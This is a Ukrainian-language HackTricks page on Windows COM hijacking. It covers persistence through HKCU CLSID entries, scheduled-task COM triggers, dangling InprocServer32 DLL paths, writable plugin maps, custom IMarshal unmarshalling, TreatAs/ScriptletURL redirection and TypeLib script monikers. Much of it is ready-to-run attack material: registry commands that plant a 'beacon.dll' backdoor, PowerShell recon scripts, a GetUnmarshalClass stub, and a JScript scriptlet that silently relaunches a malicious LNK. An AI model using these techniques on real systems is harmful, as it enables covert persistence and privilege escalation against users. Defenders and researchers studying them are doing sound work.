# <span class="translation-source-anchor" id="com-hijacking"></span>Перехоплення COM

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="searching-non-existent-com-components"></span>Пошук неіснуючих COM-компонентів

Оскільки користувачі можуть змінювати значення HKCU, **перехоплення COM** можна використовувати як **механізм закріплення**. За допомогою `procmon` легко знайти запитані записи реєстру COM, яких ще не існує і які може створити зловмисник. Стандартні фільтри:

- операції **RegOpenKey** .
- де значення _Result_ — **NAME NOT FOUND**.
- а шлях _Path_ закінчується на **InprocServer32**.

Корисні варіанти для пошуку:

- Також шукайте відсутні ключі **`LocalServer32`** . Деякі класи COM є позапроцесними серверами й запускають EXE-файл, контрольований зловмисником, замість DLL.
- Окрім `InprocServer32`, шукайте операції з реєстром **`TreatAs`** і **`ScriptletURL`** . У нещодавніх матеріалах про виявлення загроз і шкідливе ПЗ постійно звертають на них увагу, оскільки вони трапляються набагато рідше за звичайні реєстрації COM, а отже, є вагомими індикаторами.
- Клонуючи реєстрацію в HKCU, скопіюйте легітимне значення **`ThreadingModel`** з оригінального `HKLM\Software\Classes\CLSID\{CLSID}\InprocServer32`. Неправильна модель часто порушує активацію та робить перехоплення помітним.<sup>[[3]](#references)</sup>
- У 64-розрядних системах перевіряйте обидва представлення — 64- та 32-розрядне (`procmon.exe` і `procmon64.exe`, `HKLM\Software\Classes` і `HKLM\Software\Classes\WOW6432Node`), оскільки 32-розрядні програми можуть використовувати іншу реєстрацію COM.

Визначивши, який неіснуючий COM-компонент імітувати, виконайте наведені нижче команди. _Будьте обережні: імітація COM-компонента, який завантажується кожні кілька секунд, може бути надмірною._

```bash
New-Item -Path "HKCU:Software\Classes\CLSID" -Name "{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}"
New-Item -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}" -Name "InprocServer32" -Value "C:\beacon.dll"
New-ItemProperty -Path "HKCU:Software\Classes\CLSID\{AB8902B4-09CA-4bb6-B78D-A8F59079A8D5}\InprocServer32" -Name "ThreadingModel" -Value "Both"
```

### <span class="translation-source-anchor" id="hijackable-task-scheduler-com-components"></span>Компоненти COM планувальника завдань, придатні для перехоплення

Завдання Windows використовують настроювані тригери для виклику об’єктів COM. Оскільки вони запускаються через планувальник завдань, легше передбачити, коли саме спрацюють ці тригери.

<pre class="language-powershell"><code class="lang-powershell"># Show COM CLSIDs
$Tasks = Get-ScheduledTask

foreach ($Task in $Tasks)
{
  if ($Task.Actions.ClassId -ne $null)
  {
    if ($Task.Triggers.Enabled -eq $true)
    {
      $usersSid = "S-1-5-32-545"
      $usersGroup = Get-LocalGroup | Where-Object { $_.SID -eq $usersSid }

      if ($Task.Principal.GroupId -eq $usersGroup)
      {
        Write-Host "Task Name: " $Task.TaskName
        Write-Host "Task Path: " $Task.TaskPath
        Write-Host "CLSID: " $Task.Actions.ClassId
        Write-Host
      }
    }
  }
}

# Sample Output:
<strong># Task Name:  Example
</strong># Task Path:  \Microsoft\Windows\Example\
# CLSID:  {1936ED8A-BD93-3213-E325-F38D112938E1}
# [more like the previous one...]</code></pre>

Переглянувши результат, можна, наприклад, вибрати компонент, який запускатиметься **щоразу, коли користувач входить у систему** .

Зазвичай, якщо пошукати CLSID **{1936ED8A-BD93-3213-E325-F38D112938EF}** у **HKEY\CLASSES\ROOT\CLSID** , а також у HKLM і HKCU, виявиться, що в HKCU цього значення немає.

```bash
# Exists in HKCR\CLSID\
Get-ChildItem -Path "Registry::HKCR\CLSID\{1936ED8A-BD93-3213-E325-F38D112938EF}"

Name           Property
----           --------
InprocServer32 (default)      : C:\Windows\system32\some.dll
               ThreadingModel : Both

# Exists in HKLM
Get-Item -Path "HKLM:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}" | ft -AutoSize

Name                                   Property
----                                   --------
{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1} (default) : MsCtfMonitor task handler

# Doesn't exist in HKCU
PS C:\> Get-Item -Path "HKCU:Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}"
Get-Item : Cannot find path 'HKCU:\Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}' because it does not exist.
```

Тоді можна просто створити запис у HKCU, і щоразу під час входу користувача запускатиметься ваш бекдор.

## <span class="translation-source-anchor" id="dangling-com-registrations-and-custom-marshaling"></span>Застарілі реєстрації COM і користувацьке маршалювання

Загальносистемна реєстрація COM може стати способом розміщення шкідливої DLL без змін у реєстрі. Шукайте значення `InprocServer32`, для якого DLL відсутня, а кінцевий шлях може створити або змінити користувач із низькими привілеями. Розміщення DLL з точно такою самою назвою змушує будь-який процес, що активує CLSID, завантажити код зловмисника. У прикладі CrossDevice зареєстрований шлях мав вигляд `%PROGRAMDATA%\CrossDevice\CrossDevice.Streaming.Source.dll`, тож звичайний користувач міг створити відсутній дочірній каталог і DLL.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="writable-plugin-maps-as-privileged-com-activation-paths"></span>Доступні для запису карти плагінів як шляхи привілейованої активації COM

Доступна для запису карта відповідності ідентифікаторів плагінів і CLSID може дати користувачеві з нижчими привілеями змогу вибрати, який внутрішньопроцесний сервер COM завантажить привілейована служба, навіть якщо змінити загальносистемну реєстрацію класу неможливо.<sup>[[8]](#references)[[9]](#references)</sup> У згаданому випадку з `InstallService` у Windows 11 звичайні користувачі могли змінювати `StaticPluginMap`; ідентифікатор нестандартного плагіна визначав CLSID, який служба `LocalSystem` передавала до `CoCreateInstance` разом із `CLSCTX_INPROC_SERVER` і `IID_IInstallServicePlugin`.<sup>[[8]](#references)[[9]](#references)</sup> Зареєстрована DLL завантажується в процес служби, а не в окремий хост COM.<sup>[[10]](#references)</sup>

Відповідними умовами є фактичний доступ на запис до карти, доступний запит плагіна, і шлях до DLL `InprocServer32`, який може контролювати користувач із нижчими привілеями.<sup>[[8]](#references)[[9]](#references)</sup> Реєстрація CrossDevice, наведена вище, забезпечила умову щодо шляху в описаному випадку.<sup>[[8]](#references)[[9]](#references)</sup> Успішний об’єкт плагіна має надавати запитаний інтерфейс, але DLL завантажується до завершення `CoCreateInstance`; нездатність надати цей інтерфейс сама по собі не виключає виконання коду під час завантаження.<sup>[[8]](#references)[[11]](#references)</sup> Цей маршрут через диспетчеризацію служби відрізняється від наведеного нижче маршруту з користувацьким `IMarshal`. Окремий примітив, пов’язаний зі шляхом до файлу, описано в розділі [Підміна DLL](dll-hijacking/).

### <span class="translation-source-anchor" id="imarshal-as-a-cross-process-dll-load-primitive"></span>`IMarshal` як примітив завантаження DLL між процесами

Зазвичай COM представляє вказівник на інтерфейс за допомогою стандартного `OBJREF`, який відсилає отримувача до початкового об’єкта. Натомість об’єкт, що реалізує `IMarshal`, може створити користувацький `OBJREF`. Його метод `GetUnmarshalClass` надає CLSID коду, який відновить об’єкт у процесі-отримувачі. Цей CLSID не обов’язково має ідентифікувати початковий об’єкт. COM знаходить його як внутрішньопроцесний сервер і завантажує зареєстровану DLL перед викликом методу запитаного інтерфейсу.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

Мінімальна шкідлива реалізація має лише підставити відсутній CLSID у `GetUnmarshalClass`.<sup>[[5]](#references)</sup>

```c
HRESULT STDMETHODCALLTYPE GetUnmarshalClass(
    REFIID riid, void *pv, DWORD dest_context,
    void *dest_context_ptr, DWORD flags, CLSID *clsid) override
{
    return CLSIDFromString(L"{DANGLING-CLSID}", clsid);
}
```

Передайте цей об’єкт через параметр методу, що проходить через проксі, наприклад `[in] IUnknown *`. Інший варіант — `CoGetInstanceFromIStorage`, причому об’єкт із користувацьким маршалінгом також має реалізувати достатню частину `IStorage`, щоб пройти локальні перевірки. Автоматичне зворотне розмаршалювання на віддаленому сервері знаходить підставлений CLSID, тож DLL завантажується до виконання цільового методу.<sup>[[5]](#references)</sup>

Цей примітив не обмежується відсутніми реєстраціями. Він також може змусити отримувача завантажити наявну DLL із користувацьким засобом зворотного розмаршалювання та виявити вразливості в її шляху завантаження чи розмаршалювання.<sup>[[5]](#references)</sup>

Для цього ланцюжка потрібні всі наведені нижче умови:<sup>[[5]](#references)</sup>

1. CLSID, видимий на машині, вказує на відсутню або замінювану внутрішньопроцесну DLL.
2. Зловмисник може розмістити цю DLL за визначеним шляхом.
3. Активований позапроцесний COM-сервер працює з потрібним рівнем привілеїв.
4. Сервер підтримує користувацький маршалінг і надає виклик через проксі, який передає об’єкт зловмисника через межу процесів.

### <span class="translation-source-anchor" id="find-dangling-in-process-servers"></span>Пошук відсутніх внутрішньопроцесних серверів

[OleViewDotNet](https://github.com/tyranid/oleviewdotnet) і [NtObjectManager](https://github.com/googleprojectzero/sandbox-attacksurface-analysis-tools) можуть перелічити машинну базу даних COM і перевірити кожен сервер за допомогою звичайного механізму пошуку модулів Win32. Це краще за `Test-Path`, оскільки деякі реєстрації містять лише ім’я файлу й покладаються на шлях пошуку завантажувача.<sup>[[5]](#references)</sup>

```powershell
function Test-ComServer($Server) {
    try {
        Use-NtObject ($lib = Import-Win32Module -Path $Server -Flags AsDataFile) { $true }
    } catch { $false }
}

$db = Get-ComDatabase -LoadMode MachineOnly
$classes = Get-ComClass -Database $db -ServerType InProcServer32
$classes | Where-Object { -not (Test-ComServer $_.DefaultServer) } |
    Sort-Object DefaultServer | Select-Object Name, DefaultServer
```

Сприймайте результат як список кандидатів, а не як доказ можливості експлуатації. Розв’яжіть шлях так, як це робить завантажувач, а потім перевірте DACL першого наявного батьківського каталогу та цільової DLL, якщо вона вже існує. Відсутній файл має значення лише тоді, коли зловмисник може створити або підмінити шлях, який фактично розв’яже COM.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="select-and-start-a-privileged-receiver"></span>Виберіть і запустіть привілейований приймач

Перевірте кандидатні класи COM на наявність `RunAs`, прив’язки до служби, доступних інтерфейсів і проксі RPC. Клас, налаштований для роботи від імені `SYSTEM`, але не пов’язаний з іменованою службою, може не активуватися напряму, оскільки RPCSS не може його запустити. У такому разі шукайте непривілейований спосіб запуску його хоста, наприклад виконуване заплановане завдання, і відтворіть усі необхідні умови IPC або іменованої події, що не дають серверу завершити роботу.<sup>[[5]](#references)</sup>

Наприклад, у вразливому ланцюжку обробника створення об’єктів Shell хост запускався після створення очікуваної глобальної події та виклику запланованого завдання, яке може виконати користувач.<sup>[[5]](#references)</sup>

```powershell
$ev = New-NtEvent -Win32Path 'Global\ShellCreateObjectTaskReadyEvent' -InitialState $false
Start-ScheduledTask -TaskPath '\Microsoft\Windows\Shell\' -TaskName 'CreateObjectTask'
$ev.Wait()
$object = New-ComObject -Clsid '135fd325-45b7-4c30-89f8-4386961669f0'
```

Встановіть відповідність між отриманим посиланням на об’єкт і його хостом та перевірте ідентичність і політику маршалінгу. Потім перелічіть інтерфейси та перетворіть їхні проксі на IDL, щоб знайти вхідний параметр, наприклад `IUnknown *`, який дозволить маршалінгувати фальшивий об’єкт.<sup>[[5]](#references)</sup>

```powershell
$objref = Get-ComObjRef -Object $object
Get-ComProcess -ProcessId $objref.ProcessId |
    Select-Object Name, User, CustomMarshalAllowed

Get-ComInterface -Object $object
Get-ComInterface -Name '<interface>' | ConvertTo-ComSourceCode -Parse
```

### <span class="translation-source-anchor" id="custom-marshaling-protections"></span>Захист від користувацького маршалінгу

Відповідний приймач не повинен відхиляти недовірені користувацькі маршалери. Два захисти на рівні всього процесу: `EOAC_NO_CUSTOM_MARSHAL` у можливостях, переданих до `CoInitializeSecurity`, і `COMGLB_UNMARSHALING_POLICY_STRONG`, встановлений через `IGlobalOptions::Set`. За наявності символів відповідний стан можна перевірити в `combase!gCapabilities` і `combase!g_GLBOPT_UnmarshalingPolicy`; NtObjectManager показує результат як `CustomMarshalAllowed`, якщо його аналізатор процесів підтримує цю збірку Windows.<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="com-treatas-hijacking--scriptleturl"></span>Перехоплення COM TreatAs + ScriptletURL

`TreatAs` дає змогу емулювати один CLSID іншим.<sup>[[4]](#references)</sup> З погляду атак це означає, що можна не змінювати початковий CLSID, створити другий CLSID для поточного користувача, який вказує на `scrobj.dll`, а потім перенаправити справжній об’єкт COM на шкідливий за допомогою `HKCU\Software\Classes\CLSID\{Victim}\TreatAs`.

Це корисно, коли:

- цільова програма вже створює екземпляр стабільного CLSID під час входу в систему або запуску програми
- потрібне перенаправлення лише через реєстр замість заміни початкового `InprocServer32`
- потрібно виконати локальний або віддалений скриптлет `.sct` через значення `ScriptletURL`

Приклад робочого процесу (адаптовано з публічних методик Atomic Red Team і попередніх досліджень зловживання реєстром COM):

```cmd
:: 1. Create a malicious per-user COM class backed by scrobj.dll
reg add "HKCU\Software\Classes\AtomicTest" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\AtomicTest\CLSID" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}" /ve /t REG_SZ /d "AtomicTest" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /ve /t REG_SZ /d "C:\Windows\System32\scrobj.dll" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32" /v "ThreadingModel" /t REG_SZ /d "Apartment" /f
reg add "HKCU\Software\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ScriptletURL" /ve /t REG_SZ /d "file:///C:/ProgramData/atomic.sct" /f

:: 2. Redirect a high-frequency CLSID to the malicious class
reg add "HKCU\Software\Classes\CLSID\{97D47D56-3777-49FB-8E8F-90D7E30E1A1E}\TreatAs" /ve /t REG_SZ /d "{00000001-0000-0000-0000-0000FEEDACDC}" /f
```

Notes:

- `scrobj.dll` зчитує значення `ScriptletURL` і виконує вказаний `.sct`, тож корисне навантаження можна зберігати локально або завантажувати віддалено через HTTP/HTTPS.
- `TreatAs` особливо зручний, коли початкова реєстрація COM повна й стабільна в HKLM, адже замість відтворення всього дерева потрібне лише невелике перенаправлення для поточного користувача.
- Щоб перевірити це, не чекаючи на природний тригер, можна вручну створити екземпляр фальшивого ProgID/CLSID за допомогою `rundll32.exe -sta <ProgID-or-CLSID>`, якщо цільовий клас підтримує активацію STA.

## <span class="translation-source-anchor" id="com-typelib-hijacking-script-moniker-persistence"></span>Перехоплення COM TypeLib (скрипт: збереження через мономер)

Бібліотеки типів (TypeLib) визначають інтерфейси COM і завантажуються через `LoadTypeLib()`. Коли створюється екземпляр COM-сервера, ОС також може завантажити пов’язану бібліотеку типів, звернувшись до ключів реєстру в `HKCR\TypeLib\{LIBID}`. Якщо шлях до бібліотеки типів замінити на **монікер**, наприклад `script:C:\...\evil.sct`, Windows виконає скриптлет під час розв’язання бібліотеки типів — це забезпечує приховане закріплення в системі, яке спрацьовує під час звернення до поширених компонентів.

Це спостерігалося у випадку елемента керування Microsoft Web Browser (його часто завантажують Internet Explorer, програми з вбудованим WebBrowser і навіть `explorer.exe`).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="steps-powershell"></span>Кроки (PowerShell)

1) Визначте бібліотеку типів (LIBID), яку використовує CLSID із високою частотою звернень. Приклад CLSID, яким часто зловживають у ланцюжках шкідливого ПЗ: `{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}` (Microsoft Web Browser).

```powershell
$clsid = '{EAB22AC0-30C1-11CF-A7EB-0000C05BAE0B}'
$libid = (Get-ItemProperty -Path "Registry::HKCR\\CLSID\\$clsid\\TypeLib").'(default)'
$ver   = (Get-ChildItem "Registry::HKCR\\TypeLib\\$libid" | Select-Object -First 1).PSChildName
"CLSID=$clsid  LIBID=$libid  VER=$ver"
```

2) Спрямуйте шлях бібліотеки типів для поточного користувача на локальний скриптлет за допомогою монікера `script:` (права адміністратора не потрібні):

```powershell
$dest = 'C:\\ProgramData\\Udate_Srv.sct'
New-Item -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Force | Out-Null
Set-ItemProperty -Path "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver\\0\\win32" -Name '(default)' -Value "script:$dest"
```

3) Створіть мінімальний скрипт JScript `.sct`, який повторно запускає ваше основне корисне навантаження (наприклад, `.lnk`, що використовується в початковому ланцюжку):

```xml
<?xml version="1.0"?>
<scriptlet>
  <registration progid="UpdateSrv" classid="{F0001111-0000-0000-0000-0000F00D0001}" description="UpdateSrv"/>
  <script language="JScript">
    <![CDATA[
      try {
        var sh = new ActiveXObject('WScript.Shell');
        // Re-launch the malicious LNK for persistence
        var cmd = 'cmd.exe /K set X=1&"C:\\ProgramData\\NDA\\NDA.lnk"';
        sh.Run(cmd, 0, false);
      } catch(e) {}
    ]]>
  </script>
</scriptlet>
```

4) Спрацьовування — відкриття IE, запуск програми із вбудованим елементом керування WebBrowser або навіть звичайна робота в Explorer призведе до завантаження бібліотеки типів і виконання скриптлету, повторно активуючи ваш ланцюжок під час входу в систему або перезавантаження.

Очищення
```powershell
# Remove the per-user TypeLib hijack
Remove-Item -Recurse -Force "HKCU:Software\\Classes\\TypeLib\\$libid\\$ver" 2>$null
# Delete the dropped scriptlet
Remove-Item -Force 'C:\\ProgramData\\Udate_Srv.sct' 2>$null
```

Примітки
- Ту саму логіку можна застосувати до інших COM-компонентів із високою частотою звернень; спершу завжди визначайте справжній `LIBID` за допомогою `HKCR\CLSID\{CLSID}\TypeLib`.
- У 64-розрядних системах можна також заповнити підрозділ `win64` для 64-розрядних споживачів.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Перехоплення TypeLib — нова техніка закріплення в COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [2] [Check Point Research – кампанія ZipLine: складна фішингова атака на компанії США](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Переосмислення перехоплення COM (SpecterOps)](https://specterops.io/blog/2025/05/28/revisiting-com-hijacking/)
- [4] [Розділ реєстру CLSID (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/com/clsid-key-hklm)
- [5] [Project Zero — Методи експлуатації Windows: осиротілі реєстрації об’єктів COM](https://projectzero.google/2026/09/windows-dangling-com.html)
- [6] [Microsoft Learn — інтерфейс IMarshal](https://learn.microsoft.com/en-us/windows/win32/api/objidl/nn-objidl-imarshal)
- [7] [Специфікації Microsoft Open — MS-DCOM OBJREF](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-dcom/fe6c5e46-adf8-4e34-a8de-3f756c875f31)
- [8] [PoC Dark Elevator і технічний опис (califio)](https://github.com/califio/publications/tree/main/MADBugs/windows-CVE-2026-50343)
- [9] [Dark Elevator: підвищення локальних привілеїв через службу інсталяції Windows (calif.io)](https://blog.calif.io/p/dark-elevator-windows-install-service)
- [10] [Перелік CLSCTX (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/wtypesbase/ne-wtypesbase-clsctx)
- [11] [Функція CoCreateInstance (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/combaseapi/nf-combaseapi-cocreateinstance)

{{#include ../../banners/hacktricks-training.md}}

